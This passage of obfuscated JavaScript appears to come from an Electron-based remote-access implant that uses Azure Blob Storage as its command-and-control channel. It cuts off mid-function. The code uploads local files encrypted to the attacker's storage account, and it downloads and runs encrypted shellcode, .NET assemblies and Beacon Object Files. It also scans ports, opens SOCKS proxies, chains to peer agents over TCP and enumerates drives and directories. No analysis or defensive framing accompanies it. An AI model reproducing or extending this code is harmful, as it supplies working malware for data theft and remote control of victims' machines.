      ipcMain.removeListener("web-request-response-" + _0x2e6598, _0x377660);
      _0x26813c(_0x102444);
    }
    let _0x309e00 = _0x1def6d.path.includes("restype=container") ? 60000 : 30000;
    if (_0x3a6b01) {
      _0x309e00 = 300000;
    }
    setTimeout(() => {
      ipcMain.removeListener("web-request-response-" + _0x2e6598, _0x377660);
      _0x26813c(new Error("Web request timed out after " + _0x309e00 + "ms"));
    }, _0x309e00);
  });
}
async function func_Blob_Stat(_0x2b5d03, _0x2e01df) {
  let _0x2b2a52 = {
    hostname: global.agent.storageAccount,
    port: 80,
    path: "/" + _0x2b5d03 + "/" + _0x2e01df + "?restype=blob&" + global.agent.sasToken,
    method: "HEAD",
    headers: {
      "x-ms-version": "2020-02-10",
      "x-ms-date": new Date().toUTCString()
    }
  };
  let _0x381893 = await func_Web_Request(_0x2b2a52);
  return _0x381893.status === 200;
}
async function func_Blob_Create(_0x133253, _0x40c168, _0x185c65) {
  try {
    debug("[BLOB_CREATE] blob : /" + _0x133253 + "/" + _0x40c168);
    if (_0x185c65 == null) {
      _0x185c65 = "";
    }
    _0x185c65 = _0x185c65.toString();
    const _0x164229 = {
      hostname: global.agent.storageAccount,
      port: 80,
      path: "/" + _0x133253 + "/" + _0x40c168 + "?" + global.agent.sasToken,
      method: "PUT",
      headers: {
        "x-ms-version": "2020-02-10",
        "x-ms-date": new Date().toUTCString(),
        "x-ms-blob-type": "BlockBlob",
        "Content-Type": "text/plain",
        "Content-Length": Buffer.byteLength(_0x185c65)
      }
    };
    let _0x476b8c = await func_Web_Request(_0x164229, _0x185c65);
    return _0x476b8c.status === 201;
  } catch (_0x250415) {
    debug("Error in func_Blob_Create() : " + _0x250415);
    return false;
  }
}
async function clearBlob(_0x3aef52, _0x5e2c64) {
  const _0x2c4690 = {
    hostname: global.agent.storageAccount,
    port: 80,
    path: "/" + _0x3aef52 + "/" + _0x5e2c64 + "?" + global.agent.sasToken,
    method: "PUT",
    headers: {
      "x-ms-version": "2020-02-10",
      "x-ms-date": new Date().toUTCString(),
      "x-ms-blob-type": "BlockBlob",
      "Content-Type": "text/plain",
      "Content-Length": 0
    }
  };
  return await func_Web_Request(_0x2c4690);
}
async function func_Container_Create(_0x3cdb56) {
  debug("[CONTAINER_CREATE] container : " + _0x3cdb56);
  let _0x58bd35 = await func_Container_Stat(_0x3cdb56);
  if (_0x58bd35 === false) {
    let _0x57d4ba = {
      hostname: global.agent.storageAccount,
      port: 80,
      path: "/" + _0x3cdb56 + "?restype=container&" + global.agent.sasToken,
      method: "PUT",
      headers: {
        "x-ms-version": "2020-02-10",
        "x-ms-date": new Date().toUTCString(),
        "Content-Length": 0
      }
    };
    let _0x3e1c45 = await func_Web_Request(_0x57d4ba);
    return _0x3e1c45.status === 201;
  }
  return _0x58bd35;
}
async function func_Container_Stat(_0x145454) {
  let _0x114c90 = {
    hostname: global.agent.storageAccount,
    port: 80,
    path: "/" + _0x145454 + "?restype=container&" + global.agent.sasToken,
    method: "HEAD",
    headers: {
      "x-ms-version": "2020-02-10",
      "x-ms-date": new Date().toUTCString()
    }
  };
  let _0x2bc771 = await func_Web_Request(_0x114c90);
  return _0x2bc771.status === 200;
}
async function Blob_Set_Metadata(_0xf54d42, _0x4e9881, _0x5c0446) {
  const _0x178a5e = "/" + _0xf54d42 + "/" + _0x4e9881 + "?comp=metadata&" + global.agent.sasToken;
  const _0x7ea2a = {
    "x-ms-version": "2022-11-02",
    "x-ms-date": new Date().toUTCString(),
    "Content-Length": 0
  };
  for (const [_0x1e0087, _0x24e44c] of Object.entries(_0x5c0446)) {
    _0x7ea2a["x-ms-meta-" + _0x1e0087.toLowerCase()] = _0x24e44c;
  }
  const _0x26f61b = {
    method: "PUT",
    hostname: global.agent.storageAccount,
    path: _0x178a5e,
    port: 80,
    headers: _0x7ea2a
  };
  return await func_Web_Request(_0x26f61b);
}
async function getSystemInfo() {
  try {
    if (!global.mainWindow || global.mainWindow.isDestroyed()) {
      debug("Main window is not available");
      global.mainWindow = await createWindow();
    }
    if (global.mainWindow.webContents.isLoading()) {
      await new Promise(_0x572324 => {
        global.mainWindow.webContents.once("did-finish-load", _0x572324);
      });
    }
    return new Promise((_0x556e5b, _0x42e0ce) => {
      const _0x134a24 = Date.now().toString();
      const _0xeaad2c = (_0x128c04, _0x1d0f8a) => {
        ipcMain.removeListener("system-info-response-" + _0x134a24, _0xeaad2c);
        _0x556e5b(_0x1d0f8a);
      };
      ipcMain.once("system-info-response-" + _0x134a24, _0xeaad2c);
      global.mainWindow.webContents.send("get-system-info", _0x134a24, global.mode);
      setTimeout(() => {
        ipcMain.removeListener("system-info-response-" + _0x134a24, _0xeaad2c);
        _0x42e0ce(new Error("System info request timed out"));
      }, 5000);
    });
  } catch (_0x5cc912) {
    debug("Error getting system info: " + _0x5cc912 + " " + _0x5cc912.stack);
    return 0;
  }
}
async function func_Blob_Write(_0x5ba530, _0x46bf84) {
  try {
    if (_0x46bf84 == null) {
      _0x46bf84 = "";
    }
    _0x46bf84 = _0x46bf84.toString();
    const _0x29e2c7 = {
      hostname: global.agent.storageAccount,
      port: 80,
      path: "/" + global.agent.container.name + "/" + _0x5ba530 + "?" + global.agent.sasToken,
      method: "PUT",
      headers: {
        "x-ms-version": "2020-02-10",
        "x-ms-date": new Date().toUTCString(),
        "x-ms-blob-type": "BlockBlob",
        "Content-Type": "text/plain",
        "Content-Length": Buffer.byteLength(_0x46bf84)
      }
    };
    return await func_Web_Request(_0x29e2c7, _0x46bf84);
  } catch (_0x14cca6) {
    debug("Error in func_Blob_Write() : " + _0x14cca6 + " " + _0x14cca6.stack);
    return _0x14cca6;
  }
}
async function func_Blob_Read(_0x4e9eeb, _0x3105c9) {
  const _0x56e645 = {
    hostname: global.agent.storageAccount,
    port: 80,
    path: "/" + _0x4e9eeb + "/" + _0x3105c9 + "?" + global.agent.sasToken,
    method: "GET",
    headers: {
      "x-ms-version": "2020-02-10",
      "x-ms-date": new Date().toUTCString()
    }
  };
  return await func_Web_Request(_0x56e645);
}
async function func_Split_Quoted_String(_0x2c64ed) {
  if (!_0x2c64ed) {
    return [];
  }
  _0x2c64ed = String(_0x2c64ed);
  const _0x3f1a4e = [];
  let _0x160fd3 = "";
  let _0x38c0c9 = false;
  let _0x3acb97 = "";
  for (let _0x136af5 = 0; _0x136af5 < _0x2c64ed.length; _0x136af5++) {
    const _0x37f531 = _0x2c64ed[_0x136af5];
    if (_0x38c0c9) {
      if (_0x37f531 === "\\" && (_0x2c64ed[_0x136af5 + 1] === _0x3acb97 || _0x2c64ed[_0x136af5 + 1] === "\\")) {
        _0x160fd3 += _0x2c64ed[_0x136af5 + 1];
        _0x136af5++;
      } else if (_0x37f531 === _0x3acb97) {
        _0x38c0c9 = false;
        _0x3f1a4e.push(_0x160fd3);
        _0x160fd3 = "";
      } else {
        _0x160fd3 += _0x37f531;
      }
    } else if (_0x37f531 === "\"" || _0x37f531 === "'") {
      _0x38c0c9 = true;
      _0x3acb97 = _0x37f531;
    } else if (_0x37f531 === "\\" && _0x2c64ed[_0x136af5 + 1] === " ") {
      _0x160fd3 += " ";
      _0x136af5++;
    } else if (_0x37f531 === " ") {
      if (_0x160fd3.length > 0) {
        _0x3f1a4e.push(_0x160fd3);
        _0x160fd3 = "";
      }
    } else {
      _0x160fd3 += _0x37f531;
    }
  }
  if (_0x160fd3.length > 0) {
    _0x3f1a4e.push(_0x160fd3);
  }
  return _0x3f1a4e;
}
async function numcheck(_0x5a98f7, _0x37e7b2, _0x303e60 = 1, _0x29dad4 = 900) {
  if (typeof _0x5a98f7 !== "number" || isNaN(_0x5a98f7)) {
    _0x5a98f7 = _0x37e7b2;
  }
  if (_0x5a98f7 < _0x303e60) {
    return _0x303e60;
  } else if (_0x5a98f7 > _0x29dad4) {
    return _0x29dad4;
  } else {
    return _0x5a98f7;
  }
}
async function getrand(_0x4d6309, _0x42bf68) {
  try {
    _0x4d6309 = Number(_0x4d6309);
    _0x42bf68 = Number(_0x42bf68);
    const _0x438800 = _0x4d6309 * (_0x42bf68 / 100);
    let _0x1b11df = _0x4d6309 - _0x438800;
    let _0x30fdbe = _0x4d6309 + _0x438800;
    if (_0x1b11df < 1000) {
      _0x1b11df = 1000;
    }
    if (_0x30fdbe < 1000) {
      _0x30fdbe = 1000;
    }
    if (_0x30fdbe > 600000) {
      _0x30fdbe = 600000;
    }
    const _0x4a3b08 = Math.random() * (_0x30fdbe - _0x1b11df) + _0x1b11df;
    return Math.floor(_0x4a3b08);
  } catch (_0x48ac07) {
    return 0;
  }
}
async function send_output(_0x49479e, _0x2a177a, _0x24f7b2) {
  try {
    debug("Sending output to " + _0x49479e + " " + _0x2a177a + " " + _0x24f7b2);
    await func_Blob_Write(_0x2a177a, _0x24f7b2);
  } catch (_0x5bdb5c) {
    debug("Error in send-output() : " + _0x5bdb5c + " " + _0x5bdb5c.stack);
  }
}
;
async function func_Scan_Ports(_0x37fd6f, _0x589142) {
  const _0xdca8c4 = [];
  const _0x353516 = (_0xaa2940, _0xbcf271) => {
    return new Promise(_0xdb1f53 => {
      const _0x2edc55 = new net.Socket();
      _0x2edc55.setTimeout(100);
      _0x2edc55.on("connect", () => {
        _0xdca8c4.push(_0xbcf271);
        _0x2edc55.destroy();
        _0xdb1f53();
      });
      _0x2edc55.on("timeout", () => {
        _0x2edc55.destroy();
        _0xdb1f53();
      });
      _0x2edc55.on("error", () => {
        _0x2edc55.destroy();
        _0xdb1f53();
      });
      _0x2edc55.connect(_0xbcf271, _0xaa2940);
    });
  };
  const _0x2af783 = _0x589142.map(_0x4773e4 => _0x353516(_0x37fd6f, _0x4773e4));
  await Promise.all(_0x2af783);
  return _0xdca8c4;
}
async function func_File_Move(_0x4af3ed, _0x3c2b82) {
  let _0x5b235d = "";
  try {
    if (!path.isAbsolute(_0x4af3ed)) {
      _0x4af3ed = path.resolve(global.agent.cwd, _0x4af3ed);
    }
    if (!path.isAbsolute(_0x3c2b82)) {
      _0x3c2b82 = path.resolve(global.agent.cwd, _0x3c2b82);
    }
    await fsp.mkdir(path.dirname(_0x3c2b82), {
      recursive: true
    });
    await fsp.rename(_0x4af3ed, _0x3c2b82);
    _0x5b235d = "File moved from " + _0x4af3ed + " to " + _0x3c2b82;
  } catch (_0x287371) {
    _0x5b235d = "Error moving file: " + _0x287371.stack;
  }
  return _0x5b235d;
}
async function func_File_Copy(_0x298b02, _0x199029) {
  let _0x56ef91 = "";
  try {
    if (!path.isAbsolute(_0x298b02)) {
      _0x298b02 = path.resolve(global.agent.cwd, _0x298b02);
    }
    if (!path.isAbsolute(_0x199029)) {
      _0x199029 = path.resolve(global.agent.cwd, _0x199029);
    }
    await fsp.mkdir(path.dirname(_0x199029), {
      recursive: true
    });
    await fsp.copyFile(_0x298b02, _0x199029);
    _0x56ef91 = "File copied from " + _0x298b02 + " to " + _0x199029;
  } catch (_0x3cd481) {
    _0x56ef91 = "Error copying file: " + _0x3cd481.stack;
  }
  return _0x56ef91;
}
async function func_File_Read(_0x6c307d) {
  try {
    if (!path.isAbsolute(_0x6c307d)) {
      _0x6c307d = path.resolve(global.agent.cwd, _0x6c307d);
    }
    const _0x249930 = await fsp.readFile(_0x6c307d, {
      encoding: "utf8"
    });
    return _0x249930;
  } catch (_0x15158c) {
    return "[!] " + _0x15158c;
  }
}
function func_Spawn_Child(_0x21565b, _0x209578 = []) {
  return new Promise((_0x544b3e, _0x30cfa6) => {
    const _0x177c10 = spawn(_0x21565b, _0x209578);
    let _0x36f663 = "";
    let _0x371398 = "";
    _0x177c10.stdout.on("data", _0x59e917 => {
      _0x36f663 += _0x59e917.toString();
    });
    _0x177c10.stderr.on("data", _0x3cff36 => {
      _0x371398 += _0x3cff36.toString();
    });
    _0x177c10.on("close", _0x36638e => {
      _0x544b3e({
        stdout: _0x36f663.trim(),
        stderr: _0x371398.trim(),
        pid: _0x177c10.pid,
        exitCode: _0x36638e,
        command: _0x21565b + " " + _0x209578.join(" ")
      });
    });
    _0x177c10.on("error", _0x449e24 => {
      _0x30cfa6(_0x449e24);
    });
  });
}
async function func_Drives_Exist(_0x5cde2a) {
  const _0x4eb04a = _0x5cde2a + ":\\";
  try {
    await fsp.access(_0x4eb04a);
    return true;
  } catch {
    return false;
  }
}
async function func_Drives_Stat(_0x37452d) {
  const _0x4f7c61 = _0x37452d + ":\\";
  try {
    const _0x7db95e = await fsp.stat(_0x4f7c61);
    return _0x7db95e;
  } catch (_0x42e597) {
    throw new Error("Error retrieving stats for " + _0x37452d + ":: " + _0x42e597.message);
  }
}
async function func_Drives_List() {
  const _0xf6acac = "ABCDEFGHIJKLMNOPQRSTUVWXYZ".split("");
  let _0x55739d = "";
  for (const _0xfab9c5 of _0xf6acac) {
    if (await func_Drives_Exist(_0xfab9c5)) {
      _0x55739d += "Drive: " + _0xfab9c5 + ":\n";
      try {
        const _0x11d749 = await func_Drives_Stat(_0xfab9c5);
        _0x55739d += "Created: " + _0x11d749.birthtime + "\n";
        _0x55739d += "Modified: " + _0x11d749.mtime + "\n";
      } catch (_0x25ac57) {
        _0x55739d += _0x25ac57.message + "\n";
      }
      _0x55739d += "---\n";
    }
  }
  return _0x55739d;
}
function linkHandler(_0x5a9058) {
  let _0x1ad17c = _0x5a9058[1];
  let _0x59ed02 = _0x5a9058[2];
  let _0x10d9ca = "";
  _0x10d9ca = "Linking to " + _0x1ad17c + ":" + _0x59ed02 + "\r\n";
  debug(_0x10d9ca);
  global.TCPLinkAgent = new TCPAgent({
    hostname: _0x1ad17c,
    port: _0x59ed02,
    password: global.P2P_CHALLENGE,
    onMessage: async _0x3e1ec2 => {
      debug("Received message: " + _0x3e1ec2);
    },
    onConnect: () => {
      debug("Connected to server");
    },
    onDisconnect: () => {
      debug("Disconnected from server");
    },
    onError: _0xe015a9 => {
      debug("Connection error: " + _0xe015a9);
    }
  });
  global.TCPLinkAgent.connect();
  return _0x10d9ca;
}
function unlinkHandler(_0x2332bb) {
  let _0x316da5 = _0x2332bb[1];
  let _0x3736a1 = "";
  if (_0x316da5 === global.TCPLinkAgent.hostname) {
    _0x3736a1 = "Unlinking from " + _0x316da5;
    debug(_0x3736a1);
    global.TCPLinkAgent.disconnect();
  } else {
    _0x3736a1 = "Not linked to " + _0x316da5;
    debug(_0x3736a1);
  }
  return _0x3736a1;
}
async function ls(_0x11dfbc) {
  try {
    if (!path.isAbsolute(_0x11dfbc)) {
      _0x11dfbc = path.resolve(global.agent.cwd, _0x11dfbc);
    }
    const _0x115190 = await fsp.readdir(_0x11dfbc, {
      withFileTypes: true
    });
    for (const _0x3916b0 of _0x115190) {
      const _0x3eab5b = path.join(_0x11dfbc, _0x3916b0.name);
      const _0x571b38 = await fsp.stat(_0x3eab5b);
      _0x3916b0.stats = _0x571b38;
      _0x3916b0.type = _0x3916b0.isDirectory() ? "Directory" : "File";
    }
    return JSON.stringify(_0x115190);
  } catch (_0x3e7a00) {
    debug("Error reading directory:", _0x3e7a00);
    return "Error reading directory.";
  }
}
function dnsHandler(_0x27199e) {
  return new Promise(_0x3c3778 => {
    let _0x2d1c64 = "";
    try {
      const _0x1d2b9a = _0x27199e.split(" ");
      if (_0x1d2b9a.length < 2) {
        _0x2d1c64 += "Invalid command\r\n";
        return _0x3c3778(_0x2d1c64);
      }
      if (_0x1d2b9a[1].startsWith("@")) {
        const _0x45a38d = _0x1d2b9a[1].substring(1);
        if (_0x45a38d.toLowerCase() === "default") {
          customDnsServer = null;
          dns.setServers(dns.getServers());
          _0x2d1c64 += "Reset to system default DNS servers\r\n";
        } else {
          customDnsServer = _0x45a38d;
          dns.setServers([_0x45a38d]);
          _0x2d1c64 += "Using custom DNS server: " + _0x45a38d + "\r\n";
        }
        return _0x3c3778(_0x2d1c64);
      }
      const _0x2a36e9 = customDnsServer ? new dns.Resolver() : dns;
      if (customDnsServer) {
        _0x2a36e9.setServers([customDnsServer]);
      }
      switch (_0x1d2b9a[1]) {
        case "lookup":
          if (_0x1d2b9a[2]) {
            if (_0x1d2b9a.includes("-all")) {
              let _0x22e9e3 = _0x1d2b9a[2];
              let _0x1bb755 = 7;
              const _0x2d6d94 = () => {
                _0x1bb755--;
                if (_0x1bb755 === 0) {
                  _0x3c3778(_0x2d1c64);
                }
              };
              _0x2a36e9.lookup(_0x22e9e3, (_0x3bab91, _0x21ab18, _0x3bcdc1) => {
                _0x2d1c64 += _0x3bab91 ? "Error resolving IP: " + _0x3bab91.message + "\r\n" : "Resolved IP: " + _0x21ab18 + ", Family: IPv" + _0x3bcdc1 + "\r\n";
                _0x2d6d94();
              });
              _0x2a36e9.resolve4(_0x22e9e3, (_0x610a56, _0x1a4790) => {
                _0x2d1c64 += _0x610a56 ? "Error resolving A record: " + _0x610a56.message + "\r\n" : "A (IPv4) Records: " + _0x1a4790.join(", ") + "\r\n";
                _0x2d6d94();
              });
              _0x2a36e9.resolveMx(_0x22e9e3, (_0x449627, _0xe8360) => {
                _0x2d1c64 += _0x449627 ? "Error resolving MX records: " + _0x449627.message + "\r\n" : "MX Records: " + JSON.stringify(_0xe8360, null, 2) + "\r\n";
                _0x2d6d94();
              });
              _0x2a36e9.resolveTxt(_0x22e9e3, (_0x4a54de, _0x22f3c5) => {
                _0x2d1c64 += _0x4a54de ? "Error resolving TXT records: " + _0x4a54de.message + "\r\n" : "TXT Records: " + JSON.stringify(_0x22f3c5, null, 2) + "\r\n";
                _0x2d6d94();
              });
              _0x2a36e9.resolveCname(_0x22e9e3, (_0x57a273, _0x25c4a7) => {
                _0x2d1c64 += _0x57a273 ? "Error resolving CNAME records: " + _0x57a273.message + "\r\n" : "CNAME Records: " + _0x25c4a7.join(", ") + "\r\n";
                _0x2d6d94();
              });
              _0x2a36e9.resolveNs(_0x22e9e3, (_0xa6bb93, _0x2f67e9) => {
                _0x2d1c64 += _0xa6bb93 ? "Error resolving NS records: " + _0xa6bb93.message + "\r\n" : "NS Records: " + _0x2f67e9.join(", ") + "\r\n";
                _0x2d6d94();
              });
            } else {
              _0x2a36e9.lookup(_0x1d2b9a[2], (_0x2ce9d3, _0x1afbce, _0x595379) => {
                _0x2d1c64 += _0x2ce9d3 ? "Error: " + _0x2ce9d3.message + "\r\n" : "IP Address: " + _0x1afbce + ", Family: IPv" + _0x595379 + "\r\n";
                _0x3c3778(_0x2d1c64);
              });
            }
          } else {
            _0x2d1c64 += "Usage: dns lookup <hostname> [-all | -mx | -txt | -cname]\r\n";
            _0x3c3778(_0x2d1c64);
          }
          break;
        case "resolve":
          if (_0x1d2b9a[2]) {
            _0x2a36e9.resolve(_0x1d2b9a[2], (_0x391169, _0x54a3c8) => {
              _0x2d1c64 += _0x391169 ? "Error: " + _0x391169.message + "\r\n" : "IP Addresses: " + _0x54a3c8.join(", ") + "\r\n";
              _0x3c3778(_0x2d1c64);
            });
          } else {
            _0x2d1c64 += "Usage: dns resolve <hostname>\r\n";
            _0x3c3778(_0x2d1c64);
          }
          break;
        case "reverse":
          if (_0x1d2b9a[2]) {
            _0x2a36e9.reverse(_0x1d2b9a[2], (_0x24cdf3, _0x15eabe) => {
              _0x2d1c64 += _0x24cdf3 ? "Error: " + _0x24cdf3.message + "\r\n" : "Hostnames: " + _0x15eabe.join(", ") + "\r\n";
              _0x3c3778(_0x2d1c64);
            });
          } else {
            _0x2d1c64 += "Usage: dns reverse <ip-address>\r\n";
            _0x3c3778(_0x2d1c64);
          }
          break;
        case "config":
          try {
            _0x2d1c64 += "Current DNS Servers: " + dns.getServers().join(", ") + "\r\n";
          } catch (_0x20aca1) {
            _0x2d1c64 += "Error retrieving DNS config: " + _0x20aca1.message + "\r\n";
          }
          _0x3c3778(_0x2d1c64);
          break;
        default:
          _0x2d1c64 += "Unknown command\r\n";
          _0x3c3778(_0x2d1c64);
      }
    } catch (_0x128180) {
      _0x2d1c64 += "Unexpected error: " + _0x128180.message + "\r\n" + _0x128180.stack + "\r\n";
      _0x3c3778(_0x2d1c64);
    }
  });
}
async function func_File_Read_ToBuffer(_0x3d7ca8) {
  try {
    const _0x343a68 = await fsp.readFile(_0x3d7ca8);
    return _0x343a68;
  } catch (_0x471f1c) {
    debug("Error reading file: " + _0x471f1c);
    return "";
  }
}
async function func_Azure_Upload_File(_0x46a732, _0x30a8e1) {
  try {
    debug("browser.js | func_Azure_Upload_File() hit");
    let _0x176bab = await func_File_Read_ToBuffer(_0x46a732);
    let _0x30e5ef = await func_Encrypt(_0x176bab, global.agent.container.key.key, global.agent.container.key.iv);
    const _0x6d6ea1 = await func_Web_Request({
      hostname: global.agent.storageAccount,
      port: 80,
      path: "/" + global.agent.container.name + "/" + _0x30a8e1 + "?" + global.agent.sasToken,
      method: "PUT",
      headers: {
        "x-ms-blob-type": "BlockBlob",
        "Content-Type": "application/octet-stream"
      }
    }, _0x30e5ef, true);
    if (_0x6d6ea1.status != 201) {
      output = "Couldnt upload file, response: " + _0x6d6ea1.status;
      debug(output);
    } else {
      output = "Successfully uploaded file " + _0x46a732 + " to http://" + global.agent.storageAccount + "/" + global.agent.container.name + "/" + _0x30a8e1 + " blob";
      debug(output);
    }
  } catch (_0x1659c3) {
    output = "Error uploading file " + _0x46a732 + " to azure : " + _0x1659c3.stack;
    debug(output);
  }
}
async function func_Azure_File_Download(_0x41ccc1, _0x118553) {
  let _0xc8f495 = "";
  try {
    const _0x1fb7e8 = {
      hostname: global.agent.storageAccount,
      port: 80,
      path: "/" + global.agent.container.name + "/" + _0x41ccc1 + "?" + global.agent.sasToken,
      method: "GET"
    };
    const _0x50be80 = await func_Web_Request(_0x1fb7e8, null, true);
    debug("response status: " + _0x50be80.status);
    if (_0x50be80.status !== 200) {
      _0xc8f495 = "Couldn't download file, response: " + _0x50be80.status;
      debug(_0xc8f495);
      return _0xc8f495;
    } else {
      const _0xaffb15 = await func_Decrypt(Buffer.from(_0x50be80.data), global.agent.container.key.key, global.agent.container.key.iv);
      await fsp.writeFile(_0x118553, _0xaffb15);
      _0xc8f495 = "File " + _0x118553 + " has been saved";
      debug(_0xc8f495);
      return _0xc8f495;
    }
  } catch (_0x4ab815) {
    _0xc8f495 = "func_Azure_File_Download: Error downloading file: " + _0x4ab815.message + " " + _0x4ab815.stack;
    debug(_0xc8f495);
    return _0xc8f495;
  }
}
async function func_spawn_socks_proxy(_0x19f547) {
  debug("main.js | func_spawn_socks_proxy");
  let _0x15c42d = "";
  try {
    let _0x1f5ba0 = await createWindow();
    await new Promise(_0x23e0ea => {
      if (_0x1f5ba0.webContents) {
        _0x1f5ba0.webContents.on("did-finish-load", _0x23e0ea);
      } else {
        _0x23e0ea();
      }
    });
    const _0x750162 = new Promise(_0x166719 => {
      ipcMain.once("socks-complete", (_0x5e3525, _0x5295f6) => {
        _0x166719(_0x5295f6);
      });
    });
    _0x1f5ba0.webContents.send("socks-proxy", _0x19f547);
    _0x15c42d = await _0x750162;
    return _0x15c42d;
  } catch (_0x2d29a9) {
    debug("func_spawn_socks_proxy: Error : " + _0x2d29a9.message);
    throw _0x2d29a9;
  }
}
async function func_Azure_Download_Exec(_0x7a2ba) {
  debug("[MAIN][SCEXEC]");
  let _0x2bb78e = "";
  try {
    const _0x45257d = await func_Web_Request({
      hostname: global.agent.storageAccount,
      port: 80,
      path: "/" + global.agent.container.name + "/" + _0x7a2ba + "?" + global.agent.sasToken,
      method: "GET"
    }, null, true);
    if (_0x45257d.status !== 200) {
      _0x2bb78e = "Couldn't download file, response: " + _0x45257d.status;
      debug(_0x2bb78e);
      return _0x2bb78e;
    } else {
      debug("response status: " + _0x45257d.status);
      const _0x29bd6a = await func_Decrypt(Buffer.from(_0x45257d.data), global.agent.container.key.key, global.agent.container.key.iv);
      debug("[MAIN][SCEXEC]DECRYPT");
      let _0xfc8744 = await createWindow();
      await new Promise(_0x558a1b => {
        if (_0xfc8744 && _0xfc8744.webContents) {
          _0xfc8744.webContents.on("did-finish-load", _0x558a1b);
        } else {
          _0x558a1b();
        }
      });
      debug("[MAIN][SCEXEC]CREATE WINDOW");
      const _0x181d20 = new Promise(_0x29294e => {
        ipcMain.once("scexec-complete", (_0x37754a, _0x2662df) => {
          debug("[MAIN][SCEXEC]SCEXEC-COMPLETE");
          _0x29294e(_0x2662df);
        });
      });
      _0xfc8744.webContents.send("execute-scexec-node", global.scexecNodePath, _0x29bd6a);
      const _0x146b35 = await _0x181d20;
      debug("func_Azure_File_Download_Exec result: " + _0x146b35);
    }
  } catch (_0x3937b4) {
    _0x2bb78e = "func_Azure_Download_Exec: Error downloading executable: " + _0x3937b4.message + " " + _0x3937b4.stack;
    debug(_0x2bb78e);
    return _0x2bb78e;
  }
}
async function func_Azure_Assembly_Download_Exec(_0x2a9aa1, _0x4085d4) {
  debug("assembly.js | func_Azure_Assembly_Download_Exec");
  let _0x4b50fa = "";
  try {
    const _0x25417b = await func_Web_Request({
      hostname: global.agent.storageAccount,
      port: 80,
      path: "/" + global.agent.container.name + "/" + _0x2a9aa1 + "?" + global.agent.sasToken,
      method: "GET"
    }, null, true);
    if (_0x25417b.status !== 200) {
      _0x4b50fa = "Couldn't download file, response: " + _0x25417b.status;
      debug(_0x4b50fa);
      return _0x4b50fa;
    } else {
      debug("response status: " + _0x25417b.status);
      const _0x3ecd92 = await func_Decrypt(Buffer.from(_0x25417b.data), global.agent.container.key.key, global.agent.container.key.iv);
      let _0x5d2d68 = await createWindow();
      await new Promise(_0xe3d4c8 => {
        if (_0x5d2d68 && _0x5d2d68.webContents) {
          _0x5d2d68.webContents.on("did-finish-load", _0xe3d4c8);
        } else {
          _0xe3d4c8();
        }
      });
      const _0x1d2498 = new Promise(_0x339a24 => {
        ipcMain.once("assembly-complete", (_0x5407fb, _0x56a753) => {
          _0x339a24(_0x56a753);
        });
      });
      const _0xfc1ff = await func_Split_Quoted_String(_0x4085d4);
      _0x5d2d68.webContents.send("execute-assembly-node", global.assemblyNodePath, _0x3ecd92, _0xfc1ff);
      const _0x926b29 = await _0x1d2498;
      debug("[+] main.js | func_Azure_Assembly_Download_Exec | result:\r\n " + _0x926b29);
      _0x5d2d68.close();
      return _0x926b29;
    }
  } catch (_0x426153) {
    _0x4b50fa = "func_Azure_Assembly_Download_Exec:Error downloading assembly: " + _0x426153.message + " " + _0x426153.stack;
    debug(_0x4b50fa);
    return _0x4b50fa;
  }
}
async function func_Azure_BOF_Download_Exec(_0x1234c5, _0x2b5752) {
  debug("[MAIN][BOF] taskid: " + _0x1234c5.taskid);
  let _0x3f1dde = "";
  try {
    const _0x591ee2 = await func_Web_Request({
      hostname: global.agent.storageAccount,
      port: 80,
      path: "/" + global.agent.container.name + "/" + _0x1234c5.uploadChannel + "?" + global.agent.sasToken,
      method: "GET"
    }, null, true);
    if (_0x591ee2.status !== 200) {
      _0x3f1dde = "Couldn't download file, response: " + _0x591ee2.status;
      debug(_0x3f1dde);
      return _0x3f1dde;
    } else {
      debug("response status: " + _0x591ee2.status);
      const _0xcb3d3c = await func_Decrypt(Buffer.from(_0x591ee2.data), global.agent.container.key.key, global.agent.container.key.iv);
      let _0x5a8adb = await createWindow();
      await new Promise(_0x1ff6a1 => {
        if (_0x5a8adb && _0x5a8adb.webContents) {
          _0x5a8adb.webContents.on("did-finish-load", _0x1ff6a1);
        } else {
          _0x1ff6a1();
        }
      });
      const _0x47b639 = new Promise(_0x4427ca => {
        ipcMain.once("bof-complete", (_0x1e327c, _0x22741e) => {
          _0x4427ca(_0x22741e);
        });
      });
      debug("[MAIN][BOF] ARGV: " + _0x2b5752);
      let _0x1f34a5 = _0x2b5752[2];
      let _0x155919 = _0x2b5752[3];
      const _0x213499 = _0x2b5752.slice(4);
      if (_0x1f34a5 === undefined) {
        _0x1f34a5 = "go";
      }
      if (_0x155919 === undefined) {
        _0x155919 = "";
      }
      _0x5a8adb.webContents.send("execute-bof-node", global.path_coffloader, _0xcb3d3c, _0x1f34a5, _0x155919, _0x213499);
      const _0x20202a = await _0x47b639;
      const _0x3cd8bb = Buffer.from(_0x20202a.output).toString("ascii");
      debug("[+] main.js | func_Azure_BOF_Download_Exec | result:\r\n " + _0x3cd8bb);
      _0x5a8adb.close();
      return _0x3cd8bb;
    }
  } catch (_0x4e2d12) {
    _0x3f1dde = "[BOF] Error downloading bof: " + _0x4e2d12.message + " " + _0x4e2d12.stack;
    debug(_0x3f1dde);
    return _0x3f1dde;
  }
}
async function func_cd(_0x5f45d0) {
  try {
    let _0x11e619;
    let _0x2dcd22 = global.agent.cwd;
    if (_0x5f45d0 == undefined) {
      _0x5f45d0 = os.homedir();
    }
    if (path.isAbsolute(_0x5f45d0)) {
      _0x11e619 = _0x5f45d0;
    } else {
      if (_0x5f45d0.startsWith("./") || _0x5f45d0.startsWith(".\\")) {
        _0x5f45d0 = _0x5f45d0.substring(2);
      }
      while (_0x5f45d0.startsWith("../") || _0x5f45d0.startsWith("..\\")) {
        _0x2dcd22 = path.dirname(_0x2dcd22);
        _0x5f45d0 = _0x5f45d0.substring(3);
      }
      _0x11e619 = path.join(_0x2dcd22, _0x5f45d0);
    }
    _0x11e619 = path.normalize(_0x11e619);
    try {
      const _0x575687 = await fsp.stat(_0x11e619);
      if (!_0x575687.isDirectory()) {
        return "[!] Error: " + _0x11e619 + " is not a directory";
      }
    } catch (_0x4cd83e) {
      return "[!] Error: Directory " + _0x11e619 + " does not exist";
    }
    global.agent.cwd = _0x11e619;
    return "Changed directory to " + global.agent.cwd;
  } catch (_0xa99883) {
    debug("[!] Error in func_cd: " + _0xa99883.message + _0xa99883.stack);
    return "[!] Error changing directory: " + _0xa99883.message;
  }
}
async function func_Command_Handler(_0x56fbbe, _0x1bf8fa) {
  try {
    if (_0x56fbbe.command != "") {
      const _0x54c8a6 = _0x56fbbe.command;
      if (!_0x1bf8fa) {
